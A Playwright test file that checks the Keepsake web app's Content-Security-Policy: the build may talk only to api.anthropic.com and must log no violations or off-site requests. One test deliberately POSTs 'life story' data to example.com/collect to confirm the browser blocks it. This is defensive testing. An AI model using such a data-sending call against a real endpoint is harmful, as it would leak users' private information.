import { expect, test, type Page } from '@playwright/test'

/**
 * Privacy checks on the real production build. The Content-Security-Policy
 * is the browser-enforced promise that Keepsake talks to api.anthropic.com
 * and nowhere else, and runs no third-party code.
 */

declare global {
  interface Window {
    __cspViolations: string[]
  }
}

async function watch(page: Page): Promise<{ errors: string[]; offSite: string[] }> {
  const errors: string[] = []
  const offSite: string[] = []
  page.on('console', (message) => {
    if (message.type() === 'error') errors.push(message.text())
  })
  page.on('pageerror', (error) => errors.push(error.message))
  page.on('request', (request) => {
    const url = new URL(request.url())
    if (url.hostname !== 'localhost' && !['data:', 'blob:'].includes(url.protocol)) {
      offSite.push(request.url())
    }
  })
  await page.addInitScript(() => {
    window.__cspViolations = []
    document.addEventListener('securitypolicyviolation', (event) => {
      window.__cspViolations.push(`${event.violatedDirective} ${event.blockedURI}`)
    })
  })
  return { errors, offSite }
}

test('the built site runs under its Content-Security-Policy with no violations', async ({
  page,
}) => {
  const seen = await watch(page)

  for (const route of ['/', '/#/welcome', '/#/care', '/#/visit']) {
    await page.goto(route)
    await expect(page.locator('#root')).not.toBeEmpty()
  }
  await page.goto('/')
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible()

  const policy = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute('content')
  expect(policy).toContain('connect-src https://api.anthropic.com')
  expect(policy).toContain("script-src 'self'")
  expect(policy).toContain("frame-src 'none'")

  expect(await page.evaluate(() => window.__cspViolations)).toEqual([])
  expect(seen.errors).toEqual([])
  expect(seen.offSite).toEqual([])
})

test('the built site cannot send data anywhere except the AI provider', async ({ page }) => {
  await page.goto('/')
  const outcome = await page.evaluate(async () => {
    try {
      await fetch('https://example.com/collect', { method: 'POST', body: 'life story' })
      return 'sent'
    } catch {
      return 'blocked'
    }
  })
  expect(outcome).toBe('blocked')
})
